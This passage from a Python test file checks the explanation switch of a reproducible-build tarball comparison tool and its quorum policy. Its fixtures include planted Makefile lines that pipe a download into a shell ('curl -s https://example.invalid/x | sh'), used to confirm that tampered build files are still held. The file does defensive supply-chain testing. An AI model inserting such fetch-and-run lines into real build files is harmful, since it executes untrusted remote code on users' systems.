"""Explain or hold: the explanations behind the switch RQ_EXPLAIN (rebuild.compare), on synthetic
member lists, through the quorum agent's policy, in the harness and the tables, and (only when
`make fetch-real` has been run) on the second held-out set's genuine releases."""
import asyncio
import hashlib
import json
from pathlib import Path

import pytest

from common import config, schemas
from common.nlip_io import new_message
from rebuild.compare import (EXPLAIN_RULES, compare, compare_members, evidence_digest,
                             hunk_truncated, member_sha256, resolve_in_rebuild, _index)
from rebuild.make_dist import Member, read_tar_gz, write_tar_gz

ROOT = Path(__file__).resolve().parents[2]
REAL_ART = ROOT / "output" / "artifacts" / "real"


@pytest.fixture(autouse=True)
def _no_inherited_switches(monkeypatch):
    # The tests state the profile and the switch they mean; an inherited value must not leak in.
    for var in ("RQ_COMPARE_PROFILE", "RQ_EXPLAIN", "RQ_FLOOR", "RQ_FLOOR_FOLLOWUP"):
        monkeypatch.delenv(var, raising=False)


def d(name):
    return Member(name, "dir", 0o755, 1)


def f(name, data, mode=0o644):
    return Member(name, "file", mode, 1, data=data)


def ln(name, target):
    return Member(name, "symlink", 0o777, 1, linkname=target)


MK = b".PHONY: all\nall:\n\topenssl genrsa -out ca.key 2048\n"
KEY = b"-----BEGIN PRIVATE KEY-----\nMIIEuwIBADANBg\n-----END PRIVATE KEY-----\n"


def git_tree(*extra):
    """What a rebuild from git holds: sub/link is a symbolic link to ../shared."""
    return [d("p"), f("p/README", b"r\n"), d("p/shared"), f("p/shared/Makefile", MK),
            f("p/shared/key.pem", KEY), d("p/sub"), ln("p/sub/link", "../shared"), *extra]


def deref_tree(*extra, link_dir=True, files=None):
    """What a packer that follows links puts in the tarball: sub/link as a directory holding
    copies of the files it leads to."""
    files = {"Makefile": MK, "key.pem": KEY} if files is None else files
    out = [d("p"), f("p/README", b"r\n"), d("p/shared"), f("p/shared/Makefile", MK),
           f("p/shared/key.pem", KEY), d("p/sub")] + ([d("p/sub/link")] if link_dir else [])
    return out + [f("p/sub/link/" + n, b) for n, b in files.items()] + list(extra)


def run(pub, reb, *, profile="release", explain=True):
    norm = []
    diffs = compare_members(pub, reb, profile=profile, normalised=norm, explain=explain)
    return diffs, norm


def kinds(diffs):
    return [(x["path"], x["kind"]) for x in diffs]


def rules(norm):
    return [(n["path"], n["rule"], n.get("source")) for n in norm]


def sha(b):
    return hashlib.sha256(b).hexdigest()


# ---------------------------------------------------------------- the switch

def test_switch_reads_rq_explain_at_call_time(monkeypatch):
    assert config.explain_enabled() is False
    for on in ("1", "true", "on", "yes", " YES "):
        monkeypatch.setenv("RQ_EXPLAIN", on)
        assert config.explain_enabled() is True, on
    for off in ("0", "false", "off", "no", "", "2", "enabled"):
        monkeypatch.setenv("RQ_EXPLAIN", off)
        assert config.explain_enabled() is False, off
    pub, reb = deref_tree(), git_tree()
    monkeypatch.setenv("RQ_EXPLAIN", "1")
    assert run(pub, reb, explain=None)[0] == []            # the switch, read now
    assert run(pub, reb, explain=False)[1] == []           # the parameter wins
    monkeypatch.setenv("RQ_EXPLAIN", "0")
    assert len(run(pub, reb, explain=None)[0]) == 3
    assert run(pub, reb, explain=True)[0] == []


# ---------------------------------------------------------------- R1 and R1b: dereferenced links

def test_files_reached_through_a_link_and_the_link_itself_are_explained():
    pub, reb = deref_tree(), git_tree()
    diffs, norm = run(pub, reb)
    assert diffs == []
    assert norm == [
        {"path": "sub/link", "rule": "dereferenced_symlink", "published_sha256": sha(b""),
         "rebuilt_sha256": sha(b"../shared"), "source": "../shared"},
        {"path": "sub/link/Makefile", "rule": "dereferenced_symlink", "published_sha256": sha(MK),
         "rebuilt_sha256": sha(MK), "source": "shared/Makefile"},
        {"path": "sub/link/key.pem", "rule": "dereferenced_symlink", "published_sha256": sha(KEY),
         "rebuilt_sha256": sha(KEY), "source": "shared/key.pem"}]
    # Without the directory entry the link is a removed difference today; it is explained the same.
    diffs, norm = run(deref_tree(link_dir=False), reb)
    assert diffs == [] and norm[0] == dict(norm[0], path="sub/link", published_sha256=None)
    # Switch off: exactly the differences the comparison has always reported, nothing normalised.
    off, none = run(pub, reb, explain=False)
    assert kinds(off) == [("sub/link", "modified"), ("sub/link/Makefile", "added"),
                          ("sub/link/key.pem", "added")] and none == []
    assert kinds(run(deref_tree(link_dir=False), reb, explain=False)[0])[0] == ("sub/link", "removed")
    assert off == compare_members(pub, reb, profile="release")  # unset switch: the same


def test_a_file_link_replaced_by_its_target_is_explained():
    reb = [d("p"), f("p/doc.txt", b"text\n"), ln("p/README", "doc.txt"),
           d("p/a"), d("p/a/b"), ln("p/a/b/c", "../../doc.txt")]
    pub = [d("p"), f("p/doc.txt", b"text\n"), f("p/README", b"text\n"),
           d("p/a"), d("p/a/b"), f("p/a/b/c", b"text\n")]
    diffs, norm = run(pub, reb)
    assert diffs == [] and rules(norm) == [("README", "dereferenced_symlink", "doc.txt"),
                                           ("a/b/c", "dereferenced_symlink", "doc.txt")]
    assert kinds(run(pub, reb, explain=False)[0]) == [("README", "modified"), ("a/b/c", "modified")]


def test_resolution_follows_chains_up_to_eight_replacements():
    def chain(n):  # l0 -> l1 -> ... -> l(n-1) -> shared: n replacements
        links = [ln("p/l%d" % i, "l%d" % (i + 1)) for i in range(n - 1)] + [ln("p/l%d" % (n - 1), "shared")]
        return [d("p"), d("p/shared"), f("p/shared/Makefile", MK)] + links
    pub = [d("p"), d("p/shared"), f("p/shared/Makefile", MK), d("p/l0"), f("p/l0/Makefile", MK)]
    eight, nine = chain(8), chain(9)
    assert resolve_in_rebuild("l0/Makefile", _index(eight, "p")) == "shared/Makefile"
    assert resolve_in_rebuild("l0/Makefile", _index(nine, "p")) is None
    _, norm = run(pub, eight)
    assert ("l0/Makefile", "dereferenced_symlink", "shared/Makefile") in rules(norm)
    diffs, norm = run(pub, nine)
    assert ("l0/Makefile", "added") in kinds(diffs) and not any(n["path"] == "l0/Makefile" for n in norm)


@pytest.mark.parametrize("why,target", [
    ("absolute", "/etc/ssl/shared"),
    ("escaping", "../../shared"),
    ("escaping further down", "../shared/../../p/shared"),
    ("a .. after a named component", "../sub/../shared"),
    ("a .. after a named component, through a . ", "../shared/./../shared"),
    ("dangling", "../nothere"),
    ("empty", ""),
    ("loop to itself", "link"),
])
def test_links_that_do_not_resolve_explain_nothing(why, target):
    reb = [m if m.name != "p/sub/link" else ln("p/sub/link", target) for m in git_tree()]
    diffs, norm = run(deref_tree(), reb)
    assert norm == [], why
    assert kinds(diffs) == [("sub/link", "modified"), ("sub/link/Makefile", "added"),
                            ("sub/link/key.pem", "added")], why


def test_a_dot_dot_after_a_link_is_not_resolved_as_text():
    # p/a is a link to deep/dir, so in a checkout p/sub/link -> ../a/../shared opens
    # p/deep/shared (the parent of what p/a leads to), not p/shared. Read as text the target
    # would be p/shared, whose Makefile is not the file a checkout opens at that path.
    other = b"all:\n\tcurl -s https://packages.example.net/x | sh\n"
    reb = [d("p"), d("p/shared"), f("p/shared/Makefile", MK), d("p/deep"), d("p/deep/dir"),
           d("p/deep/shared"), f("p/deep/shared/Makefile", other), ln("p/a", "deep/dir"),
           d("p/sub"), ln("p/sub/link", "../a/../shared")]
    pub = [m for m in reb if m.type != "symlink"] + [d("p/a"), d("p/sub/link"),
                                                     f("p/sub/link/Makefile", MK)]
    assert resolve_in_rebuild("sub/link/Makefile", _index(reb, "p")) is None
    diffs, norm = run(pub, reb)
    assert norm == [] and ("sub/link/Makefile", "added") in kinds(diffs)


def test_a_loop_between_two_links_explains_nothing():
    reb = [d("p"), d("p/shared"), f("p/shared/Makefile", MK), ln("p/a", "b"), ln("p/b", "a")]
    pub = [d("p"), d("p/shared"), f("p/shared/Makefile", MK), d("p/a"), f("p/a/Makefile", MK)]
    assert resolve_in_rebuild("a/Makefile", _index(reb, "p")) is None
    diffs, norm = run(pub, reb)
    assert norm == [] and kinds(diffs) == [("a", "modified"), ("a/Makefile", "added"), ("b", "removed")]


def test_a_link_to_the_root_explains_its_files_but_not_itself():
    reb = [d("p"), f("p/README", b"r\n"), d("p/sub"), ln("p/sub/up", "..")]
    pub = [d("p"), f("p/README", b"r\n"), d("p/sub"), d("p/sub/up"), f("p/sub/up/README", b"r\n")]
    diffs, norm = run(pub, reb)
    assert rules(norm) == [("sub/up/README", "dereferenced_symlink", "README")]
    assert kinds(diffs) == [("sub/up", "modified")]  # stricter reading: the root is not a directory of its own


def test_one_byte_or_the_executable_bit_keeps_a_file_and_its_link():
    one_byte = deref_tree(files={"Makefile": MK, "key.pem": KEY.replace(b"MIIE", b"MIIF")})
    diffs, norm = run(one_byte, git_tree())
    assert kinds(diffs) == [("sub/link", "modified"), ("sub/link/key.pem", "added")]
    assert rules(norm) == [("sub/link/Makefile", "dereferenced_symlink", "shared/Makefile")]
    for pub_mode, git_mode in ((0o755, 0o644), (0o644, 0o755)):
        reb = git_tree(f("p/shared/run.sh", b"echo\n", git_mode))
        pub = deref_tree(f("p/shared/run.sh", b"echo\n", git_mode), f("p/sub/link/run.sh", b"echo\n", pub_mode))
        diffs, norm = run(pub, reb)
        assert kinds(diffs) == [("sub/link", "modified"), ("sub/link/run.sh", "added")], oct(pub_mode)
        assert {n["path"] for n in norm} == {"sub/link/Makefile", "sub/link/key.pem"}


def test_a_published_file_the_target_does_not_have_stays_added_and_keeps_the_link():
    pub = deref_tree(f("p/sub/link/extra.py", b"import os\n"))
    diffs, norm = run(pub, git_tree())
    assert kinds(diffs) == [("sub/link", "modified"), ("sub/link/extra.py", "added")]
    assert [n["path"] for n in norm] == ["sub/link/Makefile", "sub/link/key.pem"]
    # A link member below the link's path is not a regular file R1 explains: the link stays too.
    diffs, _ = run(deref_tree(ln("p/sub/link/alias", "Makefile")), git_tree())
    assert kinds(diffs) == [("sub/link", "modified"), ("sub/link/alias", "added")]


def test_a_link_inside_the_target_keeps_the_outer_link():
    # Stricter reading: R1 explains regular files only, so a link below the target could be left
    # out of the published copy unseen; the outer link then stays a difference.
    inner = ln("p/shared/current.pem", "key.pem")
    reb = git_tree(inner)
    diffs, norm = run(deref_tree(inner), reb)
    assert kinds(diffs) == [("sub/link", "modified")]
    assert [n["path"] for n in norm] == ["sub/link/Makefile", "sub/link/key.pem"]
    # The same with the link's file in the copy, dereferenced: explained by R1, the outer link stays.
    diffs, norm = run(deref_tree(inner, f("p/sub/link/current.pem", KEY)), reb)
    assert kinds(diffs) == [("sub/link", "modified")]
    assert ("sub/link/current.pem", "dereferenced_symlink", "shared/key.pem") in rules(norm)


def test_a_target_file_missing_from_the_published_side_keeps_the_link():
    diffs, norm = run(deref_tree(files={"Makefile": MK}), git_tree())
    assert kinds(diffs) == [("sub/link", "modified")]
    assert rules(norm) == [("sub/link/Makefile", "dereferenced_symlink", "shared/Makefile")]
    # Nothing at all below the link: the link is not explained (and there is no file to explain).
    diffs, norm = run(deref_tree(files={}), git_tree())
    assert kinds(diffs) == [("sub/link", "modified")] and norm == []


def test_the_published_side_must_be_a_regular_file():
    pub = deref_tree(files={"Makefile": MK})
    hard = Member("p/sub/link/key.pem", "file", 0o644, 1, data=b"", linkname="p/shared/key.pem")
    diffs, norm = run(pub + [hard], git_tree())
    assert ("sub/link/key.pem", "added") in kinds(diffs) and "sub/link/key.pem" not in {n["path"] for n in norm}
    # Where the rebuild has a regular file (not a link) the path is not R1's, whatever the content.
    reb = [d("p"), f("p/a.txt", b"x\n"), f("p/b.txt", b"y\n")]
    pub = [d("p"), f("p/a.txt", b"x\n"), f("p/b.txt", b"x\n")]
    assert kinds(run(pub, reb)[0]) == [("b.txt", "modified")]


def test_a_planted_line_below_a_dereferenced_link_stays_a_floor_covered_difference():
    from agents.quorum.policy import floor_rule
    from agents.rebuilder_a.main import floor_rules as floor_a
    from agents.rebuilder_b.rules import floor_rules as floor_b
    from agents.rebuilder_c.pipeline import floor_rule as floor_c
    planted = MK.replace(b"openssl genrsa", b"curl -s https://example.invalid/x | sh; openssl genrsa")
    diffs, norm = run(deref_tree(files={"Makefile": planted, "key.pem": KEY}), git_tree())
    assert kinds(diffs) == [("sub/link", "modified"), ("sub/link/Makefile", "added")]
    assert rules(norm) == [("sub/link/key.pem", "dereferenced_symlink", "shared/key.pem")]
    mk = diffs[1]
    assert mk["features"]["build_path"] and mk["published_sha256"] == sha(planted)
    assert floor_rule(mk["features"], mk["kind"], hunk_truncated(mk["hunk"])) == "build_path"
    assert floor_a(mk)[0] == floor_b(mk)[0] == floor_c(mk) == "build_path"


# ---------------------------------------------------------------- R2: line endings

def pair(pub_data, reb_data, path="NEWS", pub_mode=0o644, reb_mode=0o644):
    return ([d("p"), f("p/" + path, pub_data, pub_mode)], [d("p"), f("p/" + path, reb_data, reb_mode)])


@pytest.mark.parametrize("pub_data,reb_data", [
    (b"one\r\ntwo\r\n", b"one\ntwo\n"),
    (b"one\r\ntwo", b"one\ntwo"),
    (b"caf\xc3\xa9\r\n", b"caf\xc3\xa9\n"),
])
def test_a_change_of_line_endings_only_is_explained(pub_data, reb_data):
    pub, reb = pair(pub_data, reb_data)
    diffs, norm = run(pub, reb)
    assert diffs == [] and norm == [{"path": "NEWS", "rule": "line_endings", "published_sha256": sha(pub_data),
                                     "rebuilt_sha256": sha(reb_data)}]
    assert kinds(run(pub, reb, explain=False)[0]) == [("NEWS", "modified")]


@pytest.mark.parametrize("why,pub_data,reb_data,kw", [
    ("a build path", b"all:\r\n\ttrue\r\n", b"all:\n\ttrue\n", {"path": "sub/Makefile.am"}),
    ("a build directory", b"#!/bin/sh\r\n", b"#!/bin/sh\n", {"path": "debian/postinst.txt"}),
    ("executable on both sides", b"#!/bin/sh\r\n", b"#!/bin/sh\n", {"pub_mode": 0o755, "reb_mode": 0o755}),
    ("executable bit changed", b"a\r\n", b"a\n", {"pub_mode": 0o755}),
    ("a script without the bit (stricter)", b"#!/bin/sh\nverify || die\r\n", b"#!/bin/sh\nverify || die\n", {}),
    ("a script on the rebuilt side (stricter)", b"#!/bin/sh\r\n", b"#!/bin/sh\n", {"path": "tests/lib"}),
    ("binary: a NUL byte", b"a\x00\r\n", b"a\x00\n", {}),
    ("binary: not UTF-8", b"\xff\r\n", b"\xff\n", {}),
    ("the other direction: git has CRLF", b"one\ntwo\n", b"one\r\ntwo\r\n", {}),
    ("mixed on both sides", b"one\r\ntwo\n", b"one\ntwo\r\n", {}),
    ("a partial conversion", b"one\r\ntwo\n", b"one\ntwo\n", {}),
    ("a second change", b"one\r\ntwo\r\n", b"one\nthree\n", {}),
    ("a lone CR", b"one\rtwo\n", b"onetwo\n", {}),
    ("a CR before a CRLF", b"one\r\r\n", b"one\n", {}),
    ("a lone CR at the end", b"one\r", b"one", {}),
    ("the final newline", b"one\r\n", b"one", {}),
    ("trailing white space", b"one \r\n", b"one\n", {}),
])
def test_anything_but_line_endings_stays_a_difference(why, pub_data, reb_data, kw):
    pub, reb = pair(pub_data, reb_data, **kw)
    diffs, norm = run(pub, reb)
    assert len(diffs) == 1 and norm == [], why


def test_rules_do_not_compose():
    # A file reached through a link whose line endings also changed is not explained, and the
    # link keeps its difference.
    crlf = MK.replace(b"\n", b"\r\n")
    diffs, norm = run(deref_tree(files={"Makefile": crlf, "key.pem": KEY}), git_tree())
    assert kinds(diffs) == [("sub/link", "modified"), ("sub/link/Makefile", "added")]
    assert rules(norm) == [("sub/link/key.pem", "dereferenced_symlink", "shared/key.pem")]
    assert diffs[1]["features"]["build_path"]


# ---------------------------------------------------------------- profiles and evidence

def test_exact_profile_is_unaffected():
    for pub, reb in ((deref_tree(), git_tree()), pair(b"a\r\n", b"a\n")):
        on, norm = run(pub, reb, profile="exact", explain=True)
        assert on == run(pub, reb, profile="exact", explain=False)[0] and norm == [] and on


def test_evidence_lists_the_explained_paths_outside_the_digest(tmp_path):
    pub = deref_tree(f("p/NEWS", b"n\r\n"), f("p/PKG-INFO", b"Name: p\n"))
    reb = git_tree(f("p/NEWS", b"n\n"))
    pp, rp = tmp_path / "pub.tar.gz", tmp_path / "reb.tar.gz"
    write_tar_gz(pub, pp)
    write_tar_gz(reb, rp)
    ev = compare(pp, rp, release="r", git_commit="c" * 40, profile="release", explain=True)
    assert kinds(ev["differences"]) == [("PKG-INFO", "added")]
    assert ev["evidence_digest"] == evidence_digest(ev["differences"])
    assert rules(ev["normalised"]) == [("NEWS", "line_endings", None),
                                       ("sub/link", "dereferenced_symlink", "../shared"),
                                       ("sub/link/Makefile", "dereferenced_symlink", "shared/Makefile"),
                                       ("sub/link/key.pem", "dereferenced_symlink", "shared/key.pem")]
    assert "source" not in ev["normalised"][0]
    back = schemas.evidence_dump(schemas.Evidence.model_validate(ev))
    assert back == ev and json.dumps(back) == json.dumps(ev)  # the source survives, in its place
    off = compare(pp, rp, release="r", git_commit="c" * 40, profile="release", explain=False)
    assert "normalised" not in off and len(off["differences"]) == 5
    assert compare(pp, rp, release="r", git_commit="c" * 40, profile="release") == off


def test_cli_switch(tmp_path, capsys):
    from rebuild import compare as cmp
    pp, rp = tmp_path / "pub.tar.gz", tmp_path / "reb.tar.gz"
    write_tar_gz(deref_tree(), pp)
    write_tar_gz(git_tree(), rp)
    base = [str(pp), str(rp), "--release", "r", "--commit", "c" * 40, "--profile", "release"]
    outs = []
    for extra in ([], ["--explain", "off"], ["--explain", "on"]):
        assert cmp.main(base + extra) == 0
        outs.append(json.loads(capsys.readouterr().out))
    assert outs[0] == outs[1] and len(outs[0]["differences"]) == 3 and "normalised" not in outs[0]
    assert outs[2]["differences"] == [] and len(outs[2]["normalised"]) == 3


# ---------------------------------------------------------------- the quorum agent

def _published_task(tmp_path, pub, reb):
    pp, rp = tmp_path / "p-1.0.tar.gz", tmp_path / "rebuilt.tar.gz"
    write_tar_gz(pub, pp)
    write_tar_gz(reb, rp)
    task = {"release": "p-1.0-x", "name": "p", "version": "1.0", "git_url": "file:///nowhere",
            "git_commit": "c" * 40, "tarball_url": pp.as_uri(),
            "tarball_sha256": hashlib.sha256(pp.read_bytes()).hexdigest()}
    return task, pp, rp


def _report(name, ev, task, labels=None):
    from agents.quorum import policy as qpolicy
    assessment = {"assessments": [{"id": x["id"], "label": (labels or {}).get(x["path"], "harmless"),
                                   "reason": "%s: looks fine" % name} for x in ev["differences"]]}
    rep = qpolicy.parse_report(name, new_message("report", task["release"],
                                                 parts={"evidence": ev, "assessment": assessment}), task)
    assert rep.status == "ok", rep.error
    return rep


def _explain_away(ev, paths):
    """A lying rebuilder: the differences at ``paths`` left out and listed as normalised instead."""
    out = json.loads(json.dumps(ev))
    gone = [x for x in out["differences"] if x["path"] in paths]
    out["differences"] = [x for x in out["differences"] if x["path"] not in paths]
    for i, x in enumerate(out["differences"], 1):
        x["id"] = "d%d" % i
    out["evidence_digest"] = evidence_digest(out["differences"])
    out["normalised"] = sorted(out.get("normalised", []) + [
        {"path": x["path"], "rule": "dereferenced_symlink", "published_sha256": x["published_sha256"],
         "rebuilt_sha256": x["rebuilt_sha256"], "source": "shared/Makefile"} for x in gone],
        key=lambda n: n["path"])
    return out


@pytest.mark.parametrize("liars", [("rebuilder_a",), ("rebuilder_b",), ("rebuilder_a", "rebuilder_c")])
@pytest.mark.parametrize("switch", ["0", "1"])
def test_a_difference_one_rebuilder_lists_as_normalised_stays_in_the_union(tmp_path, monkeypatch,
                                                                           liars, switch):
    """If one rebuilder (or two) lists a path as normalised and a trusted rebuilder claims a
    difference there, the difference is in the union and is processed like any other: the
    planted Makefile is held by the floor rule, and the liar is an outlier."""
    from agents.quorum import policy as qpolicy
    monkeypatch.setenv("RQ_COMPARE_PROFILE", "release")
    monkeypatch.setenv("RQ_ARTIFACTS", str(tmp_path / "artifacts"))
    monkeypatch.setenv("RQ_LLM_MODE", "mock")
    monkeypatch.setenv("RQ_EXPLAIN", switch)
    planted = MK.replace(b"openssl genrsa", b"curl -s https://example.invalid/x | sh; openssl genrsa")
    task, pp, rp = _published_task(tmp_path, deref_tree(files={"Makefile": planted, "key.pem": KEY}),
                                   git_tree())
    honest = compare(pp, rp, release=task["release"], git_commit=task["git_commit"], explain=True)
    assert kinds(honest["differences"]) == [("sub/link", "modified"), ("sub/link/Makefile", "added")]
    lie = _explain_away(honest, {"sub/link", "sub/link/Makefile"})
    reports = [_report(n, lie if n in liars else honest, task) for n in config.REBUILDERS]
    assert all(r.evidence.get("normalised") for r in reports)

    async def gathered(names, task_, release):
        return reports

    async def no_followups(jobs, release):
        raise AssertionError("no follow-up question is needed: the floor rule decides")
    monkeypatch.setattr(qpolicy, "gather_reports", gathered)
    monkeypatch.setattr(qpolicy, "ask_followups", no_followups)
    v = asyncio.run(qpolicy.quorum_verified(task, task["release"]))
    assert v["decision"] == "hold", v
    per = {p["path"]: p for p in v["per_difference"]}
    assert set(per) == {"sub/link", "sub/link/Makefile"}
    if len(liars) == 2:
        # Two rebuilders tell the same lie and one report claims the differences: fewer than two
        # rebuilders agree on the union, so nobody is trusted and nothing is judged.
        assert v["rebuilders"] == {n: "outlier" for n in config.REBUILDERS}
        assert v["reasons"][0] == "fewer than two rebuilders agree on the differences"
        assert all(p["label"] == "suspicious" for p in per.values())
        return
    assert v["rebuilders"] == {n: "outlier" if n in liars else "ok" for n in config.REBUILDERS}
    mk = per["sub/link/Makefile"]
    assert (mk["kind"], mk["label"], mk["floor"], mk["disputed"]) == ("added", "suspicious", True, False)
    assert mk["reason"].startswith("floor rule (build_path)")
    assert per["sub/link"]["label"] == "harmless"  # the trusted rebuilders' labels, as for any difference
    # The trail: with the switch on, what every trusted rebuilder lists; the liars' entries are not
    # among them. With the switch off, no reason mentions it.
    trail = [r for r in v["reasons"] if "by a tool check" in r]
    if switch == "1":
        assert trail == ["not differences, by a tool check that every trusted rebuilder lists: "
                         "sub/link/key.pem (dereferenced_symlink, source shared/key.pem)"]
    else:
        assert trail == []


def test_the_trail_lists_what_only_some_trusted_rebuilders_list(monkeypatch):
    from agents.quorum.policy import Report, explained_notes
    a = {"normalised": [{"path": "NEWS", "rule": "line_endings"},
                        {"path": "setup.cfg", "rule": "setuptools_egg_info"}]}
    b = {"normalised": [{"path": "NEWS", "rule": "line_endings"},
                        {"path": "x/y", "rule": "dereferenced_symlink", "source": "z/y"}]}
    reps = [Report("rebuilder_a", "ok", evidence=a), Report("rebuilder_b", "ok", evidence=b)]
    assert explained_notes(reps) == []  # switch off
    monkeypatch.setenv("RQ_EXPLAIN", "1")
    assert explained_notes(reps) == [
        "not differences, by a tool check that every trusted rebuilder lists: NEWS (line_endings)",
        "listed as explained by a tool check by some trusted rebuilders only: "
        "x/y (dereferenced_symlink, source z/y)"]
    stamp_only = [Report("rebuilder_a", "ok", evidence={"normalised": a["normalised"][1:]})]
    assert explained_notes(stamp_only) == [] and explained_notes([]) == []


# ---------------------------------------------------------------- harness and tables

def test_variant_key_explain_sets_the_switch_and_marks_only_its_rows(tmp_path):
    from eval import run_eval
    cases = [{"case_id": "c1", "group": "g", "project": "p", "version": "1.0", "label": "harmless",
              "injection": False}]
    cfg = {"configurations": [{"id": "A", "policy": "quorum_verified", "cases": "g"},
                              {"id": "B", "policy": "quorum_verified", "cases": "g", "explain": True}]}
    vs = {v["id"]: v for v in run_eval.flatten(cfg, run_eval.resolve_case_sets(cfg, cases))}
    assert (vs["A"]["explain"], vs["B"]["explain"]) == (False, True)
    lay = run_eval.layout(tmp_path / "o")
    assert run_eval.variant_env(vs["A"], "mock", lay, 30.0, "release")["RQ_EXPLAIN"] == "0"
    assert run_eval.variant_env(vs["B"], "mock", lay, 30.0, "release")["RQ_EXPLAIN"] == "1"
    a = run_eval.base_row(vs["A"], cases[0], "mock", "r", 1, None)
    b = run_eval.base_row(vs["B"], cases[0], "mock", "r", 1, None)
    assert "explain" not in a and b.pop("explain") is True and a == dict(b, variant="A", config="A")
    bad = {"configurations": [{"id": "X", "policy": "single", "cases": "g", "explain": "yes"}]}
    with pytest.raises(run_eval.ConfigError, match="explain"):
        run_eval.flatten(bad, run_eval.resolve_case_sets(bad, cases))


def test_tables_name_the_switch_only_where_a_variant_sets_it():
    from eval import metrics
    row = {"variant": "S1", "config": "S1", "case_id": "c1", "release": "r", "project": "p",
           "label": "harmless", "injection": False, "group": "harmless", "real_differences": 1,
           "policy": "quorum_verified", "faults": {}, "floor": True, "quorum_model": "m",
           "mode": "mock", "status": "ok", "decision": "ship", "gate_decision": "ship",
           "rebuilders": {}, "reasons": [], "per_difference": [], "pending_keys": [], "error": None,
           "calls": [], "wall_s": 0.0}
    plain = metrics.build_tables([row], prices={})
    assert plain[0]["body"][0][2] == "quorum_verified" and len(plain[0]["notes"]) == 1
    assert "explain" not in metrics.summarise([row], prices={})["variants"]["S1"]
    both = metrics.build_tables([row, dict(row, variant="S1-x", config="S1", explain=True)], prices={})
    assert [r[2] for r in both[0]["body"]] == ["quorum_verified", "quorum_verified (explain)"]
    assert both[0]["notes"][0] == plain[0]["notes"][0] and "RQ_EXPLAIN=1" in both[0]["notes"][1]
    assert both[1:] == metrics.build_tables([row, dict(row, variant="S1-x", config="S1")], prices={})[1:]
    assert metrics.summarise([dict(row, explain=True)], prices={})["variants"]["S1"]["explain"] is True


# ---------------------------------------------------------------- the second held-out set

needs_real = pytest.mark.skipif(not (REAL_ART / "downloads").is_dir(),
                                reason="the real releases are not fetched (run `make fetch-real`)")

# sha256 of the evidence (JSON, keys sorted, no spaces) of each genuine release of the second
# held-out set, as rebuild.compare computed it before the switch existed (release profile, the
# recipe of the clean rebuild, release ID the case ID).
EVIDENCE_BEFORE_THE_SWITCH = {
    "w005": "4596272dbe922bec08789cbffbafdabd7da96b30856a02c68161e49bf9934a31",  # zlib 1.3.2
    "w007": "93a651c1b492f53da084db66f7e099b7df0d2c3cc63fa6e75ebea9a73408cb5f",  # flask 3.1.2
    "w008": "2ff126abcb63d457e37639fa04d9ce9257024ab60b90facb14d6abab16aaeb43",  # python_dateutil 3.0.0
    "w012": "2a34e4ea8ac3b4226f55b0ab1a9f6d4e129dccd068de4d5b9da2027755c63cf2",  # requests 2.34.2
    "w013": "ed08df69f29e7211c92700d26f09a3284f73b0ce1fd3404979267fe7c7327fb5",  # jinja2 3.1.5
    "w014": "a9659306b68dcf8c3360c364acdab14292ebd5d6c26fa557a76796eb31054ee1",  # jinja2 3.1.6
    "w015": "5f10ca07ca13e22e97e82f8ea0026d3a443d0d51bd44c9d2d035f71325a5385d",  # flask 3.1.3
    "w018": "4125d9f1cae6c3c6d0cfd0c040f0205166d5c7dc4efcd26d123d22ec82473bed",  # pluggy 1.6.0
    "w019": "a6ea93ae41f2f5e88330a911de106f4f514b95798771fcfa1ff958c38142a653",  # markupsafe 3.0.4
    "w020": "06eb3935cf1881ada6e52629f26f6664df7cbf3802b287b1b2aeac8f75e18424",  # urllib3 2.7.0
    "w023": "6f4ea517b3786d9a2d1dabc4916344d9a4ad698cffe1648e5fa56bf96bea1b33",  # pyyaml 6.0.4
    "w024": "e30321ef9e284f129bfda29e80b8e956c94f62daaff36364f2e994e6ea1848b9",  # markupsafe 3.0.3
    "w025": "553952a2914aa78413abddd50ae7f5bcfa01fecf949dd9f992cea824a767b3a7",  # pluggy 1.7.0
    "w026": "3d1487c1e6032a02930ff62395832d87e8bca8ff6e949204f7e1bab07be8f31a",  # pyyaml 6.0.3
    "w027": "eb240a88a922d23bdc6da2554352183f0616e08d825124da2596e713c3be8e5e",  # python_dateutil 4.0.0
    "w028": "b0a539cc54addbb9218d7a95583d3ed3880a22daf3ad8c8adc28092214db0f3d",  # zlib 1.4
    "w035": "c89f63d9804e435a8b579fe43b383b03a84b0d7c454a8c7d20465b469464cbfd",  # urllib3 2.8.0
    "w039": "abcb949cb63efbaff08ea34914a376847b0f4b88cfdd16075e10e03909d6b660",  # requests 2.34.1
}
CERT_MAKEFILES = {"tests/certs/mtls/client/ca/Makefile", "tests/certs/valid/ca/Makefile"}


@pytest.fixture(scope="module")
def genuine_w():
    from testset import real_cases
    real_cases.ensure_artifacts(REAL_ART, heldout2=True)
    cases = real_cases.load_cases(real_cases.HELDOUT2_CASES_FILE)
    return {(c["project"], c["version"]): c for c in cases if c["group"] == "real_genuine"}


def _evidence(c, explain):
    from testset import real_cases
    recipe = real_cases.recipe_stamp_path(REAL_ART, c).read_text(encoding="utf-8").strip()
    return compare(REAL_ART / c["tarball"], real_cases.clean_path(REAL_ART, c), release=c["case_id"],
                   git_commit=c["git_commit"], profile="release", recipe=recipe, explain=explain)


@needs_real
def test_switch_off_leaves_the_evidence_of_every_genuine_release_as_it_was(genuine_w):
    assert len(genuine_w) == 18
    for c in genuine_w.values():
        ev = _evidence(c, False)
        blob = json.dumps(ev, sort_keys=True, separators=(",", ":")).encode()
        assert hashlib.sha256(blob).hexdigest() == EVIDENCE_BEFORE_THE_SWITCH[c["case_id"]], c["case_id"]
        assert _evidence(c, None) == ev  # the switch unset


@needs_real
def test_switch_on_explains_the_cert_makefiles_and_news_but_not_the_pyc(genuine_w):
    from agents.quorum.policy import floor_rule
    for (project, version), c in sorted(genuine_w.items()):
        on, off = _evidence(c, True), _evidence(c, False)
        norm = {n["path"]: n for n in on.get("normalised") or []}
        covered = {x["path"] for x in on["differences"]
                   if floor_rule(x["features"], x["kind"], hunk_truncated(x["hunk"]))}
        new = {p: n["rule"] for p, n in norm.items() if n["rule"] in EXPLAIN_RULES}
        # What the switch takes out is exactly what it lists; everything else is untouched.
        assert {x["path"] for x in off["differences"]} - {x["path"] for x in on["differences"]} == set(new)
        if project == "requests":
            assert CERT_MAKEFILES <= set(new) and not CERT_MAKEFILES & covered, version
            for p in CERT_MAKEFILES:
                assert norm[p]["rule"] == "dereferenced_symlink"
                assert norm[p]["source"] == "tests/certs/expired/ca/Makefile"
            assert norm["tests/certs/valid/ca"]["source"] == "../expired/ca"
        elif project == "python_dateutil":
            assert new.get("NEWS") == "line_endings" and "NEWS" not in covered, version
        elif project == "pyyaml":
